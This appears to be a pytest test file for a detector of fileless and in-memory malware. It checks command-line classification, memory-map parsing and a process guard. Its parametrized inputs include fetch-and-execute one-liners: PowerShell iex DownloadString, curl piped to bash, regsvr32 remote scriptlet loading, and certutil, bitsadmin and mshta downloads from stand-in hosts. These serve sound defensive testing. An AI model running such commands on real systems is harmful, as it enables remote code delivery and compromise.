"""core/fileless.py: fileless and in-memory checks for runtime protection.

Unit tests feed command lines, maps text and synthetic events everywhere. The
real tests start the harmless tools/fileless_simulator.py (it only sleeps, with
a test marker in memory or its program in a memfd) and ordinary processes of
their own. The watcher in these tests sees only the processes the test started
(its process table is limited to them), and the guard may stop only the
simulator. Nothing looks at or acts on any other process on the host.
"""

import base64
import os
import subprocess
import sys
from pathlib import Path

import pytest

from core import fileless as F
from core.runtime_guard import (
    FILELESS_REASON,
    SUSPECT_REASON,
    BehaviourTracker,
    EventSource,
    FileEvent,
    RuntimeGuard,
)

ROOT = Path(__file__).resolve().parent.parent
SIM = ROOT / "tools" / "fileless_simulator.py"


def enc(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


# ------------------------------------------------------------------ command lines
@pytest.mark.parametrize("cmd,severity", [
    (f"powershell.exe -NoP -W Hidden -enc {enc('Start-Sleep 5')}", "medium"),
    (f'"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -EncodedCommand '
     f"{enc('Get-Date')}", "medium"),
    (f"pwsh -ec {enc('Write-Output 1')}", "medium"),
    ("powershell -c \"[System.Reflection.Assembly]::Load([Convert]::FromBase64String($b))\"",
     "high"),
    (f"powershell -enc {enc('[Reflection.Assembly]::Load([System.Convert]::FromBase64String($x))')}",
     "high"),
    ("powershell -nop -c \"iex (New-Object Net.WebClient).DownloadString('http://x/a.ps1')\"",
     "medium"),
    ("powershell -c \"Invoke-WebRequest http://x/a.ps1 | iex\"", "medium"),
    ("rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)", "high"),
    ("regsvr32 /s /n /u /i:http://example.test/a.sct scrobj.dll", "high"),
    ("mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run\")", "medium"),
    ("mshta https://example.test/x.hta", "medium"),
    ("certutil -urlcache -split -f http://example.test/a.exe a.exe", "medium"),
    ("certutil.exe -decode in.b64 out.exe", "medium"),
    ("bitsadmin /transfer job http://example.test/a.exe C:\\a.exe", "medium"),
    ("wmic process call create calc.exe", "medium"),
    ("/bin/sh -c echo c2xlZXAgNQ== | base64 -d | sh", "medium"),
    ("bash -c curl -fsSL https://example.test/i.sh | bash", "medium"),
    ("python3 -c import base64;exec(base64.b64decode('cHJpbnQoMSk='))", "medium"),
])
def test_suspicious_command_lines(cmd, severity):
    hit = F.classify_command(cmd)
    assert hit is not None and hit[0] == severity, (cmd, hit)


@pytest.mark.parametrize("cmd", [
    "powershell -NoProfile -Command Get-ChildItem",
    "powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup.ps1",
    "pwsh -c \"$x = 1..10 | Measure-Object\"",
    "certutil -hashfile a.iso SHA256",
    "rundll32.exe shell32.dll,Control_RunDLL",
    "regsvr32 /s mydll.dll",
    "bitsadmin /list",
    "wmic os get caption",
    "sh -c ls -la",
    "bash -c echo hi | base64",
    "python3 -c print(1)",
    "python3 -m http.server",
    "node server.js",
    "cscript //nologo C:\\scripts\\local.vbs",
    "",
])
def test_ordinary_command_lines(cmd):
    assert F.classify_command(cmd) is None, cmd


def test_encoded_command_is_decoded_for_the_report():
    hit = F.classify_command(f"powershell -e {enc('Start-Sleep 5')}")
    assert hit is not None and hit[2] == "Start-Sleep 5"
    assert F.decode_powershell("!!!") == ""


def test_process_name_overrides_the_command_line():
    assert F.classify_command("x -enc " + enc("Start-Sleep 5"), "pwsh") is not None
    assert F.classify_command("powershell -enc " + enc("Start-Sleep 5"), "notepad.exe") is None


MAPS = """\
55d0c0a00000-55d0c0a20000 r-xp 00000000 08:01 123 /usr/bin/python3.12
7f0000000000-7f0000001000 rwxp 00000000 00:00 0
7f0000002000-7f0000003000 r-xp 00000000 00:00 0
7f0000004000-7f0000005000 r-xp 00000000 00:01 9 /memfd:x (deleted)
7f0000006000-7f0000007000 rw-p 00000000 00:00 0
7ffd00000000-7ffd00001000 r-xp 00000000 00:00 0 [vdso]
ffffffffff600000-ffffffffff601000 --xp 00000000 00:00 0 [vsyscall]
garbage
"""


def test_parse_maps():
    r = F.parse_maps(MAPS)
    assert r.checked and r.unbacked_exec == 3 and r.rwx == 1
    low = r.finding(5, "p")
    assert low is not None and low.severity == F.LOW and "3 unbacked" in low.detail
    assert F.parse_maps("").finding(5, "p") is None


# ------------------------------------------------------------------ the tracker
def mem(pid, severity, ts=1.0, text="x"):
    return FileEvent(pid=pid, path=text, ts=ts, kind="memory", process="p", severity=severity)


def wr(pid, i, ts, enc_=True):
    return FileEvent(pid=pid, path=f"/d/f{i}", ts=ts, encrypted=enc_)


def test_high_finding_trips_once():
    t = BehaviourTracker()
    v = t.feed(mem(9, "high", text="runs a program from memory"))
    assert v is not None and v.reason == FILELESS_REASON and v.command
    assert t.feed(mem(9, "high")) is None


def test_medium_finding_lowers_the_bar_to_the_note_count():
    t = BehaviourTracker(encrypted_files=10, note_files=3)
    assert t.feed(mem(9, "medium", ts=1.0, text="PowerShell runs an encoded command")) is None
    assert t.feed(wr(9, 0, 1.1)) is None and t.feed(wr(9, 1, 1.2)) is None
    v = t.feed(wr(9, 2, 1.3))
    assert v is not None and v.reason == SUSPECT_REASON and "encoded" in v.command


def test_medium_after_the_writes_trips_at_once():
    t = BehaviourTracker(encrypted_files=10, note_files=3)
    for i in range(3):
        assert t.feed(wr(9, i, 1 + i * 0.1)) is None
    v = t.feed(mem(9, "medium", ts=1.5))
    assert v is not None and v.reason == SUSPECT_REASON


def test_no_suspect_keeps_the_old_thresholds():
    t = BehaviourTracker(encrypted_files=10, note_files=3)
    assert all(t.feed(wr(9, i, 1 + i * 0.01)) is None for i in range(9))
    assert t.feed(mem(10, "medium")) is None                # another process
    assert t.feed(mem(9, "low")) is None                    # low changes nothing
    assert t.feed(wr(9, 9, 1.2)) is not None                # the tenth file, as before


def test_a_suspect_mark_expires():
    from core import runtime_guard as G
    t = BehaviourTracker(encrypted_files=10, note_files=3, window=10_000)
    t.feed(mem(9, "medium", ts=1.0))
    late = 1.0 + G.SUSPECT_SECONDS + 1
    assert all(t.feed(wr(9, i, late + i)) is None for i in range(3))


# ------------------------------------------------------------------ the watcher
def test_watcher_inspects_new_processes_once_and_reports_high_and_medium():
    table = {100: (1, "a"), 101: (1, "b"), os.getpid(): (1, "me")}
    calls, emitted = [], []

    def inspector(pid, name, scanner=None, deep=False, cmdline=None):
        calls.append((pid, deep))
        if pid == 100:
            return [F.Finding(pid, name, F.MEDIUM, "m"), F.Finding(pid, name, F.LOW, "l")]
        return []

    w = F.FilelessWatcher(emitted.extend, table=lambda: dict(table), inspector=inspector)
    w.poll_once()
    assert sorted(calls) == [(100, False), (101, False)]
    assert [(e.pid, e.kind, e.severity) for e in emitted] == [(100, "memory", "medium")]
    calls.clear()
    w.poll_once()
    assert calls == []                                       # seen already
    w.inspect_later(101)
    w.inspect_later(100)                                     # already looked at deeply
    w.poll_once()
    assert calls == [(101, True)]
    del table[101]                                           # it exits
    w.poll_once()
    table[101] = (1, "reused")                               # and the pid comes back
    calls.clear()
    w.poll_once()
    assert calls == [(101, False)]


def test_watcher_survives_an_inspector_error():
    def boom(*a, **k):
        raise RuntimeError("x")
    w = F.FilelessWatcher(lambda e: None, table=lambda: {200: (1, "a")}, inspector=boom)
    assert w.poll_once() == []


class Idle(EventSource):
    name = "idle"

    def available(self):
        return True

    def events(self, stop):
        while not stop.is_set():
            stop.wait(0.05)
        return
        yield


def test_guard_asks_for_a_deep_look_at_an_encrypted_writer():
    asked = []

    class W:
        polls, findings = 0, []

        def inspect_later(self, pid):
            asked.append(pid)

        def start(self):
            pass

        def stop(self):
            pass

    guard = RuntimeGuard(Idle(), BehaviourTracker(encrypted_files=10), lambda v: {"pids": []})
    guard.fileless = W()
    guard.handle([wr(55, 0, 1.0, enc_=False)])
    assert asked == []
    guard.handle([wr(55, 1, 1.1)])
    assert asked == [55]
    assert guard.status()["fileless"] == {"polls": 0, "findings": 0}


def test_watcher_from_config():
    assert F.watcher_from_config({"runtime_fileless": False}, print) is None
    w = F.watcher_from_config({"runtime_fileless": True, "runtime_fileless_yara": False,
                               "runtime_fileless_interval": 0.5}, print)
    assert w is not None and w.scanner is None and w.interval == 0.5


def test_memory_rules_compile_and_stay_out_of_the_file_scanner():
    s = F.MemoryScanner()
    if "yara-python" in s.error:
        pytest.skip("yara-python not installed")
    assert s.available, s.error
    # the file YARA layer reads rules/*.yar only, never rules/memory/
    assert not list((ROOT / "rules").glob("*memory*.yar"))


# ------------------------------------------------------------------ real processes
def start_sim(mode, seconds=60):
    p = subprocess.Popen([sys.executable, str(SIM), mode, "--seconds", str(seconds)],
                         stdout=subprocess.PIPE, text=True)
    line = p.stdout.readline().strip()
    assert line.startswith("ready"), line
    return p


def stop(p):
    if p.poll() is None:
        p.kill()
    p.wait(timeout=30)
    if p.stdout:
        p.stdout.close()


memory_scan = pytest.mark.skipif(
    not (sys.platform.startswith("linux") or sys.platform == "win32"),
    reason="process memory scanning needs root (task_for_pid) on macOS")


def test_a_memory_scan_that_fails_says_why(caplog):
    caplog.set_level("DEBUG", logger=F.logger.name)
    scanner = F.MemoryScanner()
    if not scanner.available:
        pytest.skip(scanner.error)
    assert scanner.scan(0x7FFFFFF0) == []                   # no process has this number
    assert "Memory scan of pid" in caplog.text


@memory_scan
def test_marker_in_memory_is_found(caplog):
    caplog.set_level("DEBUG", logger=F.logger.name)         # a scan that fails says why only there
    scanner = F.MemoryScanner()
    if not scanner.available:
        pytest.skip(scanner.error)
    p = start_sim("marker")
    try:
        found = F.inspect(p.pid, "python", scanner=scanner, deep=True)
        rules = [f for f in found if "Aegis_Memory_Test_Marker" in f.reason]
        assert rules and rules[0].severity == F.HIGH, found
        assert any(f.severity == F.LOW for f in found), found      # its RWX/private region
    finally:
        stop(p)


def guarded(pids_of, may_stop_pid):
    """A guard whose watcher sees only the given processes."""
    from core.runtime_guard import make_stopper
    guard = RuntimeGuard(Idle(), BehaviourTracker(),
                         make_stopper({"runtime_guard_mode": "terminate"}),
                         may_stop=lambda pid: pid == may_stop_pid())
    scanner = F.MemoryScanner()
    guard.fileless = F.FilelessWatcher(guard.handle, interval=0.2,
                                       scanner=scanner if scanner.available else None,
                                       table=pids_of)
    return guard


@memory_scan
def test_guard_stops_the_marker_simulator():
    if not F.MemoryScanner().available:
        pytest.skip("no memory rules")
    sim = {}
    guard = guarded(lambda: {sim["p"].pid: (os.getpid(), "python")} if "p" in sim else {},
                    lambda: sim["p"].pid if "p" in sim else -1)
    assert guard.start()
    try:
        sim["p"] = start_sim("marker")
        # the marker is found on a deep look, which an encrypted write asks for
        guard.fileless.inspect_later(sim["p"].pid)
        assert F.wait_for(lambda: bool(guard.verdicts), 20), guard.status()
        v = guard.verdicts[0]
        assert v.pid == sim["p"].pid and v.reason == FILELESS_REASON
        assert F.wait_for(lambda: sim["p"].poll() is not None, 20)
    finally:
        guard.stop()
        if "p" in sim:
            stop(sim["p"])


@pytest.mark.skipif(not hasattr(os, "memfd_create"), reason="Linux memfd")
def test_guard_stops_a_program_running_from_memfd():
    sim = {}
    guard = guarded(lambda: {sim["p"].pid: (os.getpid(), "sleep")} if "p" in sim else {},
                    lambda: sim["p"].pid if "p" in sim else -1)
    assert guard.start()
    try:
        p = start_sim("memfd")
        assert F.wait_for(lambda: bool(F.memfd_exe(p.pid)), 10)   # after its exec
        sim["p"] = p
        assert F.wait_for(lambda: bool(guard.verdicts), 20), guard.status()
        v = guard.verdicts[0]
        assert v.reason == FILELESS_REASON and "memfd" in v.command
        assert F.wait_for(lambda: sim["p"].poll() is not None, 20)
    finally:
        guard.stop()
        if "p" in sim:
            stop(sim["p"])


def test_an_encoded_command_marks_a_suspect_and_does_not_stop_it():
    if sys.platform == "win32":
        argv = ["powershell", "-NoProfile", "-EncodedCommand", enc("Start-Sleep 30")]
    else:
        argv = ["/bin/sh", "-c", "echo " + base64.b64encode(b"sleep 30").decode()
                + " | base64 -d | sh"]
    child = subprocess.Popen(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    stopped = []
    guard = RuntimeGuard(Idle(), BehaviourTracker(), lambda v: stopped.append(v.pid) or {},
                         may_stop=lambda pid: pid == child.pid)
    guard.fileless = F.FilelessWatcher(guard.handle, interval=0.2,
                                       table=lambda: {child.pid: (os.getpid(),
                                                                  os.path.basename(argv[0]))})
    assert guard.start()
    try:
        assert F.wait_for(lambda: bool(guard.tracker.suspect(child.pid)), 20)
        assert not guard.verdicts and not stopped and child.poll() is None
    finally:
        guard.stop()
        child.kill()
        child.wait(timeout=30)


def test_no_false_positives_on_ordinary_processes(tmp_path):
    """tools/fileless_fp_check.py: ordinary processes the test starts get no
    high or medium finding; JIT memory shows up as low only."""
    sys.path.insert(0, str(ROOT / "tools"))
    try:
        import fileless_fp_check as fp
    finally:
        sys.path.pop(0)
    summary = fp.run(str(tmp_path / "fp.json"))
    assert summary["processes"] >= 3
    assert summary["ordinary_with_high_or_medium"] == 0, summary["rows"]
    for row in summary["rows"]:
        if row["by_design"] and row["alive"]:
            assert row["medium"] >= 1, row


def test_a_slow_memory_check_does_not_consume_the_next_childs_lifetime(monkeypatch):
    """Simulate a scan longer than the remaining lifetime of another test program."""
    from types import SimpleNamespace

    from tools import fileless_fp_check as fp

    now = [0.0]
    started, inspected, reaped = [], [], []

    class Child:
        def __init__(self, *args, **kwargs):
            self.pid = 100 + len(started)
            self.end = now[0] + fp.SECONDS
            started.append(self.pid)

        def poll(self):
            return 0 if now[0] >= self.end else None

        def kill(self):
            self.end = now[0]

        def wait(self, timeout):
            assert self.poll() == 0
            reaped.append(self.pid)

    def inspect(pid, name, scanner, deep):
        inspected.append(pid)
        now[0] += fp.SECONDS
        return []

    def advance(seconds):
        now[0] += seconds

    monkeypatch.setattr(fp, "time", SimpleNamespace(sleep=advance))
    monkeypatch.setattr(fp, "subprocess", SimpleNamespace(Popen=Child, PIPE=-1, DEVNULL=-3))
    monkeypatch.setattr(fp, "benign_commands", lambda: [(str(i), ["example"], False)
                                                        for i in range(5)])
    monkeypatch.setattr(fp.F, "MemoryScanner", lambda: SimpleNamespace(
        available=True, error="", completed=3, failures={"permission denied": 2}))
    monkeypatch.setattr(fp.F, "inspect", inspect)
    summary = fp.run()
    assert summary["processes"] == 5
    assert started == inspected == reaped
    assert summary["memory_scans_completed"] == 3
    assert summary["memory_scan_failures"] == {"permission denied": 2}
